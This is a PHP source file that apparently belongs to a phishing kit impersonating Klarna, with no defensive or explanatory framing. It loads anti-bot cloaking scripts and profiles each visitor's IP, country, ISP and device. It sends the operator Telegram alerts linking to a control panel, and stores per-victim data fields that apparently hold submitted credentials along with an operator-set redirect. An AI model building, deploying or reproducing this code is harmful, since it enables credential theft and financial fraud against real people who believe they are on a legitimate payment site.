<?php
@session_start();
@error_reporting(0);
@ini_set('display_errors', 0);
@ini_set('display_startup_errors', 0);
include("config.php");

// Inclure les anti__boot seulement si ce n'est pas le panel
$current_page = $_SERVER['REQUEST_URI'];
if (strpos($current_page, '/panel/') === false && strpos($current_page, '/control-panel/') === false) {
    @include("anti__boot/anti1.php");
    @include("anti__boot/anti2.php");
    @include("anti__boot/anti3.php");
    @include("anti__boot/anti4.php");
    @include("anti__boot/anti5.php");
    @include("anti__boot/anti6.php");
    @include("anti__boot/anti7.php");
    @include("anti__boot/anti8.php");
}

require_once 'detect.php';

function get_client_ip() {
    if(!empty($_SERVER['HTTP_CLIENT_IP'])) {
        $ip = $_SERVER['HTTP_CLIENT_IP'];
    } elseif(!empty($_SERVER['HTTP_X_FORWARDED_FOR'])) {
        $ip = $_SERVER['HTTP_X_FORWARDED_FOR'];
    } else {
        $ip = $_SERVER['REMOTE_ADDR'];
    }
    if($ip == '::1') $ip = '127.0.0.1';
    return $ip;
}

function get_ip_info($ip) {
    $info = array(
        'country' => 'Unknown',
        'countryCode' => 'XX',
        'isp' => 'Unknown',
        'org' => 'Unknown',
        'city' => 'Unknown'
    );
    
    if($ip == '127.0.0.1') {
        return $info;
    }
    
    $url = "http://ip-api.com/json/{$ip}?fields=status,country,countryCode,isp,org,city";
    $ch = curl_init($url);
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, 1);
    curl_setopt($ch, CURLOPT_TIMEOUT, 3);
    curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, false);
    $response = @curl_exec($ch);
    curl_close($ch);
    
    if($response) {
        $data = @json_decode($response, true);
        if($data && isset($data['status']) && $data['status'] == 'success') {
            $info['country'] = isset($data['country']) ? $data['country'] : 'Unknown';
            $info['countryCode'] = isset($data['countryCode']) ? $data['countryCode'] : 'XX';
            $info['isp'] = isset($data['isp']) ? $data['isp'] : 'Unknown';
            $info['org'] = isset($data['org']) ? $data['org'] : 'Unknown';
            $info['city'] = isset($data['city']) ? $data['city'] : 'Unknown';
        }
    }
    
    return $info;
}

function visitors() {
    $detect = new BrowserDetection();
    $ip = get_client_ip();
    $date = date("Y-m-d H:i:s");
    $usragent = $_SERVER['HTTP_USER_AGENT'];
    
    $browserName = $detect->getName();
    $browserVer = $detect->getVersion();
    $isMobile = ($detect->isMobile()) ? 'Mobile' : 'Computer';
    $platformName = $detect->getPlatform();
    
    // Get IP geolocation info
    $ipInfo = get_ip_info($ip);
    $country = $ipInfo['country'];
    $countryCode = $ipInfo['countryCode'];
    $isp = $ipInfo['isp'];
    
    $ip_file = str_replace(".", "-", $ip);
    $storageDir = "panel/storage";
    $infoFilePath = "$storageDir/{$ip_file}.json";
    
    @mkdir($storageDir, 0777, true);
    
    if (!file_exists($infoFilePath)) {
        $initial_data = array(
            "userStatus" => "<span class='online'>Online</span>",
            "id_user" => rand(10000, 99999),
            "current_page" => "Page Index",
            "user_ip" => $ip . " - " . $country,
            "timestamp" => $date,
            "user_agent" => "DEVICE: " . $isMobile . "</br>SYSTEM: " . $platformName . "</br>BROWSER: " . $browserName . "</br>COUNTRY: " . $country . "</br>ISP: " . $isp,
            "token" => "",
            "data" => array("data_1" => "", "data_2" => "", "data_3" => "", "data_4" => ""),
            "redirect_user" => ""
        );
        @file_put_contents($infoFilePath, json_encode($initial_data));
    }

    $statics_file = "$storageDir/statics.json";
    if (!file_exists($statics_file)) {
        @file_put_contents($statics_file, json_encode(array("total_visit" => 0)));
    }
    $statics_data = @json_decode(@file_get_contents($statics_file), true);
    if($statics_data) {
        $statics_data['total_visit'] += 1;
        @file_put_contents($statics_file, json_encode($statics_data));
    }

    if (!isset($_SESSION['visited'])) {
        $_SESSION['visited'] = true;
        global $apiToken, $chatid;
        
        $protocol = (!empty($_SERVER['HTTPS']) && $_SERVER['HTTPS'] !== 'off') || $_SERVER['SERVER_PORT'] == 443 ? "https://" : "http://";
        $link_panel = $protocol . $_SERVER['HTTP_HOST'] . dirname($_SERVER['REQUEST_URI']) . "/control-panel/panel.php?id_user=$ip";

        $message = " [:: NEW VISIT - KLARNA ::] \n";
        $message .= " IP: $ip\n";
        $message .= " COUNTRY: $country ($countryCode)\n";
        $message .= " ISP: $isp\n";
        $message .= " OS: $platformName\n";
        $message .= " BROWSER: $browserName $browserVer\n";
        $message .= " TIME: " . date("H:i:s - d/m/Y") . "\n";
        
        $keyboard = json_encode(array(
            "inline_keyboard" => array(
                array(
                    array("text" => " Control Panel [$ip]", "url" => "$link_panel")
                )
            )
        ));

        $parameters = array(
            "chat_id" => $chatid,
            "text" => $message,
            "reply_markup" => $keyboard
        );

        $url = "https://api.telegram.org/bot{$apiToken}/sendMessage";
        $ch = curl_init($url);
        curl_setopt($ch, CURLOPT_RETURNTRANSFER, 1);
        curl_setopt($ch, CURLOPT_POST, 1);
        curl_setopt($ch, CURLOPT_POSTFIELDS, $parameters);
        curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, false);
        @curl_exec($ch);
        curl_close($ch);
    }
}

function update_current_page($page_name) {
    $ip = get_client_ip();
    $ip_file = str_replace(".", "-", $ip);
    $storageDir = "panel/storage";
    $infoFilePath = "$storageDir/{$ip_file}.json";
    
    @mkdir($storageDir, 0777, true);
    
    if (file_exists($infoFilePath)) {
        $json_data = @file_get_contents($infoFilePath);
        $data = json_decode($json_data, true);
        if($data) {
            $data['current_page'] = $page_name;
            $data['timestamp'] = date("Y-m-d H:i:s");
            @file_put_contents($infoFilePath, json_encode($data));
        }
    }
}

function update_user_data($data_field, $value) {
    $ip = get_client_ip();
    $ip_file = str_replace(".", "-", $ip);
    $storageDir = "panel/storage";
    $infoFilePath = "$storageDir/{$ip_file}.json";
    
    @mkdir($storageDir, 0777, true);
    
    if (file_exists($infoFilePath)) {
        $json_data = @file_get_contents($infoFilePath);
        $data = json_decode($json_data, true);
        if($data) {
            $data['data'][$data_field] = $value;
            @file_put_contents($infoFilePath, json_encode($data));
        }
    }
}
?>
